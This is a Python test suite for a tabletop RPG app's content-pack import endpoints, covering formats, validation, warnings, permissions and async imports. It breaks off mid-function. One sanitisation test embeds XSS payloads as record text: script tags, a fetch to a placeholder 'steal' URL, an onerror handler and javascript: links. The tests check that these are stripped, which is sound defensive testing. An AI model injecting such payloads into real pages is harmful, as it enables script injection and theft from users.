"""Importing content packs: the affirmation, the three native shapes, and
what happens to content that is odd rather than wrong (#553).

The through-line of this file is that an import refuses loudly for exactly one
reason — the affirmation — and otherwise never silently drops a record. A bad
kind, numbers the game system's schema rejects, a duplicate name and an
over-long description all import *with a warning*, because a GM who uploads
forty monsters and gets back thirty-nine has no way to find out which one went
missing.
"""

from __future__ import annotations

import json
import logging
import uuid
from pathlib import Path

import pytest
from httpx import AsyncClient
from sqlalchemy import select

from app.models.content_pack import ContentPack
from app.models.reference_entry import ReferenceEntry
from app.reference import import_service
from app.reference.adapters import ADAPTERS, DETECT_ORDER, questboard
from app.reference.adapters.base import Licence, PackMeta
from app.reference.affirmation import (
    AFFIRMATION_TEXT,
    AFFIRMATION_TEXT_SHA256,
    AFFIRMATION_VERSION,
)
from tests.content_pack_support import (
    AFFIRMED,
    creature,
    csv_bytes,
    json_array_bytes,
    manifest,
    qbpack_bytes,
    upload_files,
)


# ── The affirmation ───────────────────────────────────────────────────────────


async def test_affirmation_endpoint_serves_the_text_the_server_hashes(
    gm_client: AsyncClient,
):
    resp = await gm_client.get("/api/content-packs/affirmation")
    assert resp.status_code == 200
    body = resp.json()
    assert body["version"] == AFFIRMATION_VERSION
    assert body["text"] == AFFIRMATION_TEXT
    assert body["text_sha256"] == AFFIRMATION_TEXT_SHA256
    assert "responsible for it" in body["text"]


async def test_import_without_the_affirmation_is_refused_with_the_text(
    admin_client: AsyncClient, game_systems, db
):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e"},
    )
    assert resp.status_code == 422
    body = resp.json()
    # `detail` is a string, like every other error body in Wayside Table — a
    # client that shows `detail` shows a sentence, not "[object Object]". The
    # wording to agree to travels beside it, not inside it.
    assert isinstance(body["detail"], str)
    assert "affirmed" in body["detail"]
    assert body["affirmation"]["version"] == AFFIRMATION_VERSION
    assert body["affirmation"]["text"] == AFFIRMATION_TEXT

    assert (await db.execute(select(ContentPack))).scalars().first() is None


async def test_import_with_a_stale_affirmation_version_is_refused(
    admin_client: AsyncClient, game_systems
):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={
            "system_key": "dnd5e",
            "affirmed": "true",
            "affirmation_version": "1970-01",
        },
    )
    assert resp.status_code == 422
    body = resp.json()
    assert "changed" in body["detail"]
    # The *current* wording comes back, which is what lets a client re-ask
    # without hard-coding the text or reloading the page.
    assert body["affirmation"]["version"] == AFFIRMATION_VERSION
    assert body["affirmation"]["text"] == AFFIRMATION_TEXT


async def test_the_affirmation_is_recorded_with_version_hash_user_and_time(
    admin_client: AsyncClient, admin_user, game_systems, db
):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text

    affirmation = resp.json()["pack"]["affirmation"]
    assert affirmation["version"] == AFFIRMATION_VERSION
    assert affirmation["text_sha256"] == AFFIRMATION_TEXT_SHA256
    assert affirmation["user_id"] == str(admin_user.id)
    assert affirmation["accepted_at"]

    pack = (await db.execute(select(ContentPack))).scalar_one()
    assert pack.affirmation == affirmation
    assert pack.imported_by == admin_user.id


# ── The three native shapes ───────────────────────────────────────────────────


async def test_a_qbpack_zip_imports(admin_client: AsyncClient, game_systems, db):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    pack = resp.json()["pack"]
    assert pack["key"] == "emberhollow-bestiary"
    assert pack["name"] == "Emberhollow Bestiary"
    assert pack["format"] == "questboard"
    assert pack["status"] == "active"
    assert pack["scope"] == "instance"
    assert pack["counts"] == {
        "records": 1,
        "by_kind": {"creature": 1},
        "warnings": 0,
    }
    assert pack["licence"]["redistributable"] is True
    assert resp.json()["mode"] == "sync"

    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert entry.name == "Gloomfen Warden"
    assert entry.slug == "gloomfen-warden"
    assert entry.kind == "creature"
    assert float(entry.level) == 4.0
    assert entry.traits == ["aberration", "bog"]
    assert entry.visibility == "members"


async def test_a_bare_json_array_imports_and_takes_its_key_from_the_filename(
    admin_client: AsyncClient, game_systems, db
):
    records = [
        creature(),
        creature(slug="cinder-moth", name="Cinder Moth", level=0.25, traits=["beast"]),
    ]
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes(records), "Marsh Notes.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    pack = resp.json()["pack"]
    assert pack["key"] == "marsh-notes"
    assert pack["counts"]["records"] == 2
    # No manifest means no licence declaration, which is a real state, not an
    # error — it is what makes the pack un-exportable later.
    assert pack["licence"]["redistributable"] is None

    names = set((await db.execute(select(ReferenceEntry.name))).scalars().all())
    assert names == {"Gloomfen Warden", "Cinder Moth"}


async def test_a_csv_imports_with_traits_split_and_fractional_levels(
    admin_client: AsyncClient, game_systems, db
):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(csv_bytes(), "emberhollow-homebrew.csv"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    assert resp.json()["pack"]["counts"] == {
        "records": 2,
        "by_kind": {"creature": 1, "spell": 1},
        "warnings": 0,
    }

    moth = (
        await db.execute(
            select(ReferenceEntry).where(ReferenceEntry.slug == "cinder-moth")
        )
    ).scalar_one()
    assert moth.kind == "creature"
    assert moth.traits == ["beast", "ember"]
    assert float(moth.level) == 0.25
    assert moth.source_ref["format"] == "questboard"


async def test_the_format_can_be_named_explicitly(
    admin_client: AsyncClient, game_systems
):
    # A file whose extension says nothing. Detection would fail; the explicit
    # format is what makes it importable.
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes(), "download"),
        data={"system_key": "dnd5e", "format": "questboard", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text


async def test_an_unknown_format_is_refused_by_name(
    admin_client: AsyncClient, game_systems
):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes(), "notes.json"),
        data={"system_key": "dnd5e", "format": "roll20", **AFFIRMED},
    )
    assert resp.status_code == 400
    assert "roll20" in resp.json()["detail"]


# ── Malformed input ───────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    ("payload", "filename", "expected"),
    [
        # `kind` inside the 512-byte sniff window is what makes this file ours
        # to complain about; without it nothing claims it (test_reference_detect).
        (b'[{"kind": "creature", "name": "Truncated"', "broken.json", "not valid JSON"),
        (b"PK\x03\x04 not really a zip", "broken.qbpack", "not a zip"),
        (b"[]", "empty.json", "no records"),
        (b"\x00\x01\x02 binary", "mystery.bin", "Could not tell what format"),
        (b'[{"level": 3}]', "nameless.json", "Could not tell what format"),
    ],
)
async def test_a_malformed_file_fails_with_a_message_and_leaves_no_pack(
    admin_client: AsyncClient, game_systems, db, payload, filename, expected
):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(payload, filename),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 400, resp.text
    assert expected in resp.json()["detail"]
    assert (await db.execute(select(ContentPack))).scalars().first() is None


async def test_a_nameless_record_fails_by_name_when_the_format_is_declared(
    admin_client: AsyncClient, game_systems, db
):
    """`[{"level": 3}]` carries no evidence of being a native pack — no kind,
    no name — so nothing detects it (see tests/test_reference_detect.py). Say
    which format it is and the reader still complains about the record itself
    rather than about the file."""
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(b'[{"level": 3}]', "nameless.json"),
        data={"system_key": "dnd5e", "format": "questboard", **AFFIRMED},
    )
    assert resp.status_code == 400, resp.text
    assert "has no name" in resp.json()["detail"]
    assert (await db.execute(select(ContentPack))).scalars().first() is None


async def test_a_qbpack_without_records_says_which_member_is_missing(
    admin_client: AsyncClient, game_systems
):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(omit_records=True), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 400
    assert "records.jsonl" in resp.json()["detail"]


async def test_a_file_that_will_not_open_passes_through_the_adapters_own_message(
    admin_client: AsyncClient, game_systems, caplog
):
    """#781, `read_pack` — the adapter's own message (written for the
    importer) still reaches `detail` unchanged; the exception is logged too,
    so the exact cause is on record even though the message isn't raw."""
    with caplog.at_level(logging.WARNING, logger="app.reference.import_service"):
        resp = await admin_client.post(
            "/api/admin/content-packs",
            files=upload_files(b"PK\x03\x04 not really a zip", "broken.qbpack"),
            data={"system_key": "dnd5e", **AFFIRMED},
        )

    assert resp.status_code == 400
    detail = resp.json()["detail"]
    assert "not a zip" in detail
    assert any("broken.qbpack" in record.getMessage() for record in caplog.records)


async def test_a_bad_record_partway_through_passes_through_the_adapters_own_message(
    admin_client: AsyncClient, game_systems, caplog
):
    """#781, `import_from_path` — same as `read_pack`: the record-level
    reader's own message passes through, and the exception is logged."""
    with caplog.at_level(logging.WARNING, logger="app.reference.import_service"):
        resp = await admin_client.post(
            "/api/admin/content-packs",
            files=upload_files(b'[{"level": 3}]', "nameless.json"),
            data={"system_key": "dnd5e", "format": "questboard", **AFFIRMED},
        )

    assert resp.status_code == 400
    detail = resp.json()["detail"]
    assert "has no name" in detail
    assert any("nameless.json" in record.getMessage() for record in caplog.records)


# ── Sanitisation ──────────────────────────────────────────────────────────────


async def test_a_script_tag_does_not_survive_and_html_becomes_markdown(
    admin_client: AsyncClient, game_systems, db
):
    hostile = creature(
        slug="ash-revenant",
        name="Ash Revenant",
        summary="<script>alert('summary')</script>Walks after the fire.",
        body_md=(
            "<h2>Ash Revenant</h2>"
            "<p>It is <strong>drawn</strong> to warm stone.</p>"
            "<script>fetch('https://example.invalid/steal')</script>"
            '<img src=x onerror="alert(1)">'
            '<a href="javascript:alert(2)">do not click</a>'
        ),
    )
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes([hostile]), "hostile.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text

    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    lowered = entry.body_md.lower()
    assert "script" not in lowered
    assert "onerror" not in lowered
    assert "javascript:" not in lowered
    assert "fetch(" not in entry.body_md
    # …and the structure survived the cleaning as Markdown.
    assert "## Ash Revenant" in entry.body_md
    assert "**drawn**" in entry.body_md
    assert "script" not in entry.summary.lower()
    assert "Walks after the fire." in entry.summary


async def test_a_javascript_url_in_plain_markdown_is_neutralised(
    admin_client: AsyncClient, game_systems, db
):
    record = creature(
        slug="quiet-lamp",
        name="Quiet Lamp",
        body_md="See [the notes](javascript:alert(1)) for the ritual.",
    )
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes([record]), "lamp.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert "javascript:" not in entry.body_md
    assert "[the notes](#)" in entry.body_md


async def test_markdown_written_as_markdown_survives_untouched(
    admin_client: AsyncClient, game_systems, db
):
    """The sanitiser must not damage what it has nothing to clean."""
    body = "It is **patient**.\n\n- waits in the reeds\n- takes the second one\n"
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes([creature(body_md=body)]), "plain.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert entry.body_md == body.strip()


async def test_an_over_long_summary_is_capped_and_the_body_is_bounded(
    admin_client: AsyncClient, game_systems, db
):
    from app.reference.sanitize import MAX_BODY_BYTES, MAX_SUMMARY_CHARS

    record = creature(
        summary="Emberhollow marsh notes. " * 40,
        body_md="The reeds close over it. " * 6000,
    )
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes([record]), "long.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    assert resp.json()["pack"]["counts"]["warnings"] == 1
    assert "shortened" in resp.json()["warnings"][0]

    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert len(entry.summary) <= MAX_SUMMARY_CHARS
    assert len(entry.body_md.encode("utf-8")) <= MAX_BODY_BYTES


# ── Things that warn rather than fail ─────────────────────────────────────────


async def test_stats_that_fail_the_schema_are_kept_as_data_with_a_warning(
    admin_client: AsyncClient, game_systems, game_system_schemas, db
):
    record = creature(
        slug="hollow-king",
        name="Hollow King",
        stats={"values": {"armor_class": 9999, "hit_points": 120}},
    )
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes([record]), "king.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    warnings = resp.json()["warnings"]
    assert len(warnings) == 1
    assert "Hollow King" in warnings[0]

    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert entry.stats is None
    assert entry.extra["unvalidated_stats"]["armor_class"] == 9999


async def test_stats_that_pass_the_schema_are_stamped_with_the_system(
    admin_client: AsyncClient, game_systems, game_system_schemas, db
):
    record = creature(
        slug="fen-drake",
        name="Fen Drake",
        stats={"values": {"armor_class": 15, "hit_points": 84}},
    )
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes([record]), "drake.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    assert resp.json()["warnings"] == []

    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert entry.stats == {
        "system": "dnd5e",
        "schema_version": 1,
        "values": {"armor_class": 15, "hit_points": 84},
    }


async def test_an_unknown_kind_imports_as_other_with_a_warning(
    admin_client: AsyncClient, game_systems, db
):
    record = creature(slug="a-custom", name="A Custom Thing")
    record["kind"] = "vehicle"
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes([record]), "custom.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    assert "'other'" in resp.json()["warnings"][0]
    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert entry.kind == "other"


async def test_duplicate_slugs_are_suffixed_rather_than_dropped(
    admin_client: AsyncClient, game_systems, db
):
    records = [
        creature(slug="gloomfen-warden", name="Gloomfen Warden"),
        creature(slug="gloomfen-warden", name="Gloomfen Warden (elder)"),
    ]
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(json_array_bytes(records), "dupes.json"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    assert resp.json()["pack"]["counts"]["records"] == 2
    slugs = sorted((await db.execute(select(ReferenceEntry.slug))).scalars().all())
    assert slugs == ["gloomfen-warden", "gloomfen-warden-2"]


async def test_a_warning_raised_by_the_adapter_reaches_the_importer(
    admin_client: AsyncClient, game_systems, db
):
    """What the *adapter* could not read has to surface too, not just what the
    pipeline could not.

    The pipeline only sees normalised records, so it can warn about a bad kind
    or a duplicate slug and nothing else. Only the adapter knows that this
    monster's armour class was the words "as tough as a door" — and a GM who is
    never told will spend a session wondering where the AC went. The `.orcbrew`
    below is invented for this test; the extension also exercises format
    detection reaching a lane-3 adapter.
    """
    brew = (
        "{:orcpub.dnd.e5/monsters\n"
        ' {:door-thing {:name "Door Thing"\n'
        '               :option-pack "Odds and Ends"\n'
        "               :size :medium\n"
        "               :type :construct\n"
        "               :hit-points 40\n"
        '               :armor-class "as tough as a door"}}}\n'
    ).encode("utf-8")

    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(brew, "odds-and-ends.orcbrew"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    body = resp.json()

    assert body["pack"]["format"] == "orcbrew"
    assert body["pack"]["counts"]["warnings"] >= 1
    assert any("':armor-class' is not a number" in w for w in body["warnings"])

    # ...and the record imported anyway, with the fields that could be read.
    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert entry.name == "Door Thing"
    assert entry.stats["values"]["hit_points"] == 40
    assert "armor_class" not in entry.stats["values"]


def _meta_reporting(*warnings: str) -> PackMeta:
    """A minimal PackMeta carrying *warnings* on the adapter's channel."""
    return PackMeta(
        key="odds",
        name="Odds and Ends",
        version=None,
        system_key="dnd5e",
        publisher=None,
        description=None,
        language="en",
        licence=Licence(
            id=None, name=None, url=None, notice=None, redistributable=None
        ),
        source_format="orcbrew",
        extra={"warnings": list(warnings)},
    )


def test_adapter_warnings_are_de_duplicated():
    """Tested directly, because a file cannot easily produce the same adapter
    warning twice: they are mostly per-content-type, and a repeat is noise."""
    meta = _meta_reporting("said once", "said once", "   ", "already known")
    outcome = import_service.NormalisedPack(meta=meta)
    outcome.warnings.append("already known")
    outcome.warning_count = 1

    import_service._collect_adapter_warnings(outcome, meta)

    assert outcome.warnings == ["already known", "said once"]
    assert outcome.warning_count == 2


def test_adapter_warnings_respect_the_stored_warning_cap():
    """A pathological pack must not be able to return ten thousand warnings;
    the count still tells the truth about how many there were."""
    limit = import_service.MAX_WARNINGS
    meta = _meta_reporting(*(f"warning {i}" for i in range(limit + 5)))
    outcome = import_service.NormalisedPack(meta=meta)

    import_service._collect_adapter_warnings(outcome, meta)

    assert len(outcome.warnings) == limit
    assert outcome.warning_count == limit + 5


# ── Re-import ─────────────────────────────────────────────────────────────────


async def test_reimport_replaces_the_records_and_keeps_the_pack_id(
    admin_client: AsyncClient, game_systems, db
):
    first = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert first.status_code == 201, first.text
    pack_id = first.json()["pack"]["id"]
    first_entry_id = (await db.execute(select(ReferenceEntry.id))).scalars().one()

    second_payload = qbpack_bytes(
        records=[
            creature(slug="cinder-moth", name="Cinder Moth", level=0.25),
            creature(slug="fen-drake", name="Fen Drake", level=6),
        ],
        pack_manifest=manifest(version="1.1"),
    )
    second = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(second_payload, "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert second.status_code == 201, second.text
    assert second.json()["pack"]["id"] == pack_id
    assert second.json()["pack"]["version"] == "1.1"
    assert second.json()["pack"]["counts"]["records"] == 2

    remaining = set((await db.execute(select(ReferenceEntry.slug))).scalars().all())
    assert remaining == {"cinder-moth", "fen-drake"}
    assert (
        await db.get(ReferenceEntry, first_entry_id)
    ) is None or first_entry_id not in remaining

    packs = (await db.execute(select(ContentPack))).scalars().all()
    assert len(packs) == 1


async def test_a_reimport_is_audited_as_a_reimport(
    admin_client: AsyncClient, game_systems, db
):
    from app.models.audit_log import AuditLog

    for _ in range(2):
        resp = await admin_client.post(
            "/api/admin/content-packs",
            files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
            data={"system_key": "dnd5e", **AFFIRMED},
        )
        assert resp.status_code == 201, resp.text

    events = (
        (
            await db.execute(
                select(AuditLog.event)
                .where(AuditLog.event.like("content_pack.%"))
                .order_by(AuditLog.created_at)
            )
        )
        .scalars()
        .all()
    )
    assert events == ["content_pack.import", "content_pack.reimport"]


# ── system.json ───────────────────────────────────────────────────────────────


async def test_a_pack_may_introduce_a_new_game_system_for_an_admin(
    admin_client: AsyncClient, game_systems, db
):
    from app.models.game_system import GameSystem

    payload = qbpack_bytes(
        pack_manifest=manifest(system_key="emberhollow-rules"),
        system_json={
            "key": "emberhollow-rules",
            "name": "Emberhollow Rules",
            "short_name": "Emberhollow",
            "aliases": ["emberhollow"],
        },
    )
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(payload, "emberhollow.qbpack"),
        data={**AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    assert any("Added the game system" in w for w in resp.json()["warnings"])
    assert resp.json()["pack"]["system_key"] == "emberhollow-rules"

    system = (
        await db.execute(
            select(GameSystem).where(GameSystem.key == "emberhollow-rules")
        )
    ).scalar_one()
    assert system.is_builtin is False


async def test_a_pack_may_not_redefine_an_existing_game_system(
    admin_client: AsyncClient, game_systems, db
):
    from app.models.game_system import GameSystem

    payload = qbpack_bytes(
        system_json={"key": "dnd5e", "name": "Not The Real One", "short_name": "X"}
    )
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(payload, "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    assert any("already exists" in w for w in resp.json()["warnings"])

    system = (
        await db.execute(select(GameSystem).where(GameSystem.key == "dnd5e"))
    ).scalar_one()
    assert system.name == "Dungeons & Dragons 5th Edition"


async def test_a_gm_may_not_introduce_a_game_system(
    gm_client: AsyncClient, campaign, game_systems
):
    payload = qbpack_bytes(
        system_json={"key": "emberhollow-rules", "name": "Emberhollow Rules"}
    )
    resp = await gm_client.post(
        f"/api/campaigns/{campaign.id}/content-packs",
        files=upload_files(payload, "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    assert any("only an administrator" in w for w in resp.json()["warnings"])


# ── Scope, defaults and the campaign route ────────────────────────────────────


async def test_a_campaign_pack_defaults_to_gm_visibility(
    gm_client: AsyncClient, campaign, game_systems, db
):
    resp = await gm_client.post(
        f"/api/campaigns/{campaign.id}/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    pack = resp.json()["pack"]
    assert pack["scope"] == "campaign"
    assert pack["campaign_id"] == str(campaign.id)
    assert pack["default_visibility"] == "gm"

    entry = (await db.execute(select(ReferenceEntry))).scalar_one()
    assert entry.visibility == "gm"


async def test_the_same_key_may_be_loaded_by_two_campaigns(
    gm_client: AsyncClient, campaign, game_systems, db, gm_user
):
    from app.models.campaign import Campaign, CampaignMember, MemberRole

    other = Campaign(name="Second Table", game_system="D&D 5e", owner_id=gm_user.id)
    db.add(other)
    await db.flush()
    db.add(CampaignMember(campaign_id=other.id, user_id=gm_user.id, role=MemberRole.gm))
    await db.flush()

    for campaign_id in (campaign.id, other.id):
        resp = await gm_client.post(
            f"/api/campaigns/{campaign_id}/content-packs",
            files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
            data={"system_key": "dnd5e", **AFFIRMED},
        )
        assert resp.status_code == 201, resp.text

    packs = (await db.execute(select(ContentPack))).scalars().all()
    assert {pack.campaign_id for pack in packs} == {campaign.id, other.id}
    assert {pack.key for pack in packs} == {"emberhollow-bestiary"}


async def test_a_player_cannot_import_into_a_campaign(
    player_client: AsyncClient, campaign_with_player, game_systems
):
    resp = await player_client.post(
        f"/api/campaigns/{campaign_with_player.id}/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 403


async def test_a_gm_cannot_import_an_instance_pack(
    gm_client: AsyncClient, game_systems
):
    resp = await gm_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 403


async def test_import_needs_a_file_or_a_url(admin_client: AsyncClient, game_systems):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 400
    assert "file or a URL" in resp.json()["detail"]


async def test_an_unknown_system_key_is_refused(
    admin_client: AsyncClient, game_systems
):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "not-a-system", **AFFIRMED},
    )
    assert resp.status_code == 400
    assert "not-a-system" in resp.json()["detail"]


# ── The asynchronous path ─────────────────────────────────────────────────────


async def test_a_large_pack_is_queued_with_its_real_key_and_a_status(
    admin_client: AsyncClient, game_systems, db, monkeypatch, tmp_path
):
    """Over the sync threshold the request must still know the pack's identity.

    The metadata read happens in the request precisely so the row can be
    created with the key from ``manifest.json`` rather than a placeholder that
    a later re-import would fail to match.
    """
    from app.reference import import_service
    from app.tasks import content_pack_tasks

    monkeypatch.setattr(import_service, "SYNC_IMPORT_BYTES", 1024)
    monkeypatch.setattr(import_service, "staging_root", lambda: tmp_path)
    enqueued: list[dict] = []
    monkeypatch.setattr(
        content_pack_tasks.import_content_pack,
        "delay",
        lambda **kwargs: enqueued.append(kwargs),
    )

    payload = qbpack_bytes(
        records=[
            creature(
                slug=f"marsh-thing-{n}",
                name=f"Marsh Thing {n}",
                body_md="It is very wet. " * 40,
            )
            for n in range(60)
        ]
    )
    assert len(payload) > 1024

    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(payload, "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text
    body = resp.json()
    assert body["mode"] == "queued"
    assert body["pack"]["status"] == "importing"
    assert body["pack"]["key"] == "emberhollow-bestiary"

    assert len(enqueued) == 1
    assert enqueued[0]["pack_id"] == body["pack"]["id"]
    staged = Path(enqueued[0]["staged_path"])
    assert staged.exists()
    # Its own name, in a directory of its own: some formats have only the
    # file's name to call the pack by.
    assert staged.name == "emberhollow.qbpack"
    assert staged.parent.parent == tmp_path

    # Nothing is written yet: an importing pack holds no records.
    assert (await db.execute(select(ReferenceEntry))).scalars().first() is None


async def test_polling_an_importing_pack_reports_its_status(
    admin_client: AsyncClient, game_systems, db, admin_user
):
    pack = ContentPack(
        scope="instance",
        campaign_id=None,
        system_id=game_systems["dnd5e"].id,
        key="slow-pack",
        name="Slow Pack",
        format="questboard",
        status="importing",
        status_detail="Reading the pack…",
    )
    db.add(pack)
    await db.flush()

    resp = await admin_client.get(f"/api/admin/content-packs/{pack.id}")
    assert resp.status_code == 200
    assert resp.json()["status"] == "importing"
    assert resp.json()["status_detail"] == "Reading the pack…"


async def test_polling_a_pack_that_does_not_exist_is_a_404(
    admin_client: AsyncClient,
):
    resp = await admin_client.get(f"/api/admin/content-packs/{uuid.uuid4()}")
    assert resp.status_code == 404


# ── The read-only surfaces ────────────────────────────────────────────────────


async def test_the_formats_endpoint_lists_the_registered_adapters(
    gm_client: AsyncClient,
):
    """Written against the registry rather than against today's roster of
    formats, so that a lane adding an adapter never has to edit this test —
    and so that what it checks is the wiring rather than the roster.
    """
    resp = await gm_client.get("/api/content-packs/formats")
    assert resp.status_code == 200
    formats = resp.json()
    ids = [entry["id"] for entry in formats]

    # Every registered adapter is served. An adapter registered under an id
    # DETECT_ORDER does not mention would otherwise vanish from this endpoint
    # with nothing anywhere saying so — `list_formats` walks DETECT_ORDER and
    # skips what it cannot find.
    assert set(ids) == set(ADAPTERS)
    assert len(ids) == len(set(ids))

    # ...in DETECT_ORDER, which is the point of that tuple: registration order
    # is import order, and import order must not be able to decide detection.
    assert ids == [format_id for format_id in DETECT_ORDER if format_id in ADAPTERS]

    # ...and the native reader is asked first. Not cosmetic: `detect` takes the
    # first yes, so whichever adapter leads decides what the rest ever see.
    assert ids[0] == "questboard"
    assert ".qbpack" in formats[0]["extensions"]

    # Each entry is its adapter's own answer rather than a copy that can drift.
    for entry in formats:
        adapter = ADAPTERS[entry["id"]]
        assert entry["name"] == adapter.display_name
        assert entry["extensions"] == list(adapter.extensions)


async def test_listing_instance_packs(admin_client: AsyncClient, game_systems):
    resp = await admin_client.post(
        "/api/admin/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text

    listed = await admin_client.get("/api/content-packs")
    assert listed.status_code == 200
    assert [pack["key"] for pack in listed.json()] == ["emberhollow-bestiary"]


async def test_a_member_can_list_their_campaigns_packs(
    gm_client: AsyncClient, campaign, game_systems
):
    resp = await gm_client.post(
        f"/api/campaigns/{campaign.id}/content-packs",
        files=upload_files(qbpack_bytes(), "emberhollow.qbpack"),
        data={"system_key": "dnd5e", **AFFIRMED},
    )
    assert resp.status_code == 201, resp.text

    mine = await gm_client.get(
        "/api/content-packs",
        params={"scope": "campaign", "campaign_id": str(campaign.id)},
    )
    assert mine.status_code == 200
    assert [pack["key"] for pack in mine.json()] == ["emberhollow-bestiary"]


async def test_a_non_member_cannot_list_a_campaigns_packs(
    player_client: AsyncClient, campaign, game_systems
):
    resp = await player_client.get(
        "/api/content-packs",
        params={"scope": "campaign", "campaign_id": str(campaign.id)},
    )
    assert resp.status_code == 403


async def test_listing_every_campaign_pack_needs_an_id_for_a_non_admin(
    gm_client: AsyncClient,
):
    resp = await gm_client.get("/api/content-packs", params={"scope": "campaign"})
    assert resp.status_code == 400
    assert "Send a campaign_id" in resp.json()["detail"]


async def test_listing_every_campaign_pack_is_allowed_for_an_admin(
    admin_client: AsyncClient,
):
    resp = await admin_client.get("/api/content-packs", params={"scope": "campaign"})
    assert resp.status_code == 200


async def test_the_content_pack_endpoints_require_a_session(
    anon_client: AsyncClient,
):
    for path in (
        "/api/content-packs",
        "/api/content-packs/affirmation",
        "/api/content-packs/formats",
    ):
        assert (await anon_client.get(path)).status_code == 401


async def test_a_json_body_may_carry_the_url_instead_of_a_file(
    admin_client: AsyncClient, game_systems, monkeypatch
):
    """The endpoint accepts JSON as well as multipart, per the spec's one POST."""
    from app.reference import import_service

    async def _fake_fetch(url, *, client=None):
